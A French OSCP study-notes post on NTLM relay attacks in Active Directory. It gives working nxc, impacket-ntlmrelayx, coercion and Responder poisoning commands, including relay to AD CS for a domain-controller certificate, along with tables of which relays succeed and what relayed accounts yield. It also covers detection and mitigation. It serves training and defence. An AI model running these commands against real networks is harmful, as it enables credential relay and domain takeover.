---
lang: fr
title: "Relais NTLM : qui peut être relayé, et vers où"
permalink: /posts/ntlm-relay-who-can-be-relayed-where/
date: 2026-12-27 11:10:00 +0100
categories: [OSCP Notes, Active Directory]
tags: [oscp, active-directory, ntlm, relay]
description: "Choisir une cible qui n'exige pas la signature, faire arriver une authentification, et lire ce que répond ntlmrelayx."
---

## Quand l'utiliser

Sur un réseau interne, quand on peut amener une machine ou un utilisateur à s'authentifier auprès de vous. Aucun mot de passe n'est nécessaire et rien n'est cassé : l'authentification est transmise à une autre machine pendant qu'elle a lieu.

## Commandes rapides

Trouvez les machines qui acceptent des sessions SMB non signées, et voyez ce que le contrôleur de domaine exige en LDAP :

```bash
nxc smb 10.10.10.0/24 --gen-relay-list targets.txt
nxc ldap 10.10.10.10 -u user -p 'password'
```

Lancez le relais vers elles. La deuxième forme garde les sessions ouvertes pour plus tard :

```bash
impacket-ntlmrelayx -tf targets.txt -smb2support
impacket-ntlmrelayx -tf targets.txt -smb2support -socks
impacket-ntlmrelayx -t http://ca01.corp.local/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
```

Faites ensuite arriver une authentification, en écoutant le réseau ou en la provoquant :

```bash
nxc smb 10.10.10.10 -u user -p 'password' -M coerce_plus
nxc smb 10.10.10.10 -u user -p 'password' -M coerce_plus -o LISTENER=10.10.14.5
```

## Comment ça marche

NTLM prouve qu'un client connaît un secret, mais ne dit pas à quel serveur cette preuve était destinée. Une machine au milieu transmet les messages et se retrouve avec une session au nom du client. La **signature** et la **liaison de canal** ferment cette brèche, car le relais n'a pas la clé.

### D'où vers où

| Reçu | Relayé vers | Fonctionne si |
|---|---|---|
| SMB ou HTTP | SMB | la cible n'exige pas la signature |
| HTTP (WebDAV, proxy) | LDAP | le contrôleur n'exige pas la signature |
| HTTP | LDAPS | pas de liaison de canal |
| SMB ou HTTP | AD CS en HTTP (ESC8) | inscription web sans liaison de canal |
| SMB | LDAP | normalement **refusé** : le client SMB demande la signature, et le MIC protège cette demande |

La dernière ligne explique beaucoup d'échecs. Pour atteindre LDAP, il faut une authentification en HTTP, par exemple depuis une machine où tourne le service WebClient.

Une authentification ne peut jamais revenir vers la machine d'où elle vient (MS08-068). Il faut au moins deux machines.

### Faire arriver l'authentification

**Sans compte**, répondez aux demandes de noms auxquelles personne ne répond (LLMNR, NBT-NS). Regardez d'abord, sans répondre :

```bash
sudo responder -I eth0 -A
```

Puis répondez, après avoir coupé les serveurs qui prendraient la place de ntlmrelayx :

```bash
sudo sed -i -E 's/^(SMB|HTTP) *= *On/\1 = Off/' /etc/responder/Responder.conf
sudo responder -I eth0
```

**Avec un compte**, la coercition demande à un serveur de vous contacter. Le module ci-dessus liste d'abord les méthodes qui marchent, puis les utilise. C'est le **compte machine** qui répond.

### Ce que vaut le compte relayé

| Compte relayé | Vers SMB | Vers LDAP | Vers AD CS |
|---|---|---|---|
| Administrateur local de la cible | extraction de la SAM, commandes | | |
| Utilisateur standard | peu | informations du domaine | certificat de cet utilisateur |
| Compte machine | peu | délégation sur lui-même | certificat de cette machine |
| Contrôleur de domaine | | | certificat, puis réplication |

### Lire la sortie

- `SUCCEED`, puis une extraction : le compte était administrateur à cet endroit.
- `SUCCEED`, puis une erreur d'accès : le relais marche, le compte ne vaut rien sur cette machine.
- `FAILED` : signature, ou compte inconnu de cette machine.
- Rien : aucune authentification n'arrive. Vérifiez votre pare-feu et les serveurs qui écoutent déjà sur les ports 80 et 445.

## Erreurs fréquentes

- **Laisser SMB et HTTP actifs dans Responder.** Il capture la réponse au lieu de la laisser au relais.
- **Choisir le contrôleur de domaine comme cible SMB.** Il exige la signature par défaut.
- **Vouloir utiliser une réponse NetNTLMv2 comme un hash.** On peut la casser ou la relayer en direct, rien d'autre.
- **Empoisonner sans limite.** De vrais utilisateurs perdent l'accès à des ressources. Limitez le périmètre avec l'option `RespondTo`.

## Détection et atténuation

- Exiger la signature SMB partout, la signature LDAP et la liaison de canal sur les contrôleurs. Les versions récentes de Windows en font une partie par défaut : vérifiez, ne supposez pas.
- Désactiver LLMNR et NBT-NS, le spouleur d'impression sur les contrôleurs, et WebClient là où il ne sert pas.
- Sur AD CS, retirer l'inscription web en HTTP, et activer la protection étendue de l'authentification.
- Réduire NTLM, en commençant par l'audit. Dans l'événement 4624, chercher une connexion NTLM d'un compte machine venant d'une adresse qui n'est pas la sienne.

## Références

- [impacket](https://github.com/fortra/impacket)
- [Signature SMB (Microsoft)](https://learn.microsoft.com/windows-server/storage/file-server/smb-signing-overview)
- [MITRE ATT&CK T1557.001 : LLMNR/NBT-NS Poisoning and SMB Relay](https://attack.mitre.org/techniques/T1557/001/)
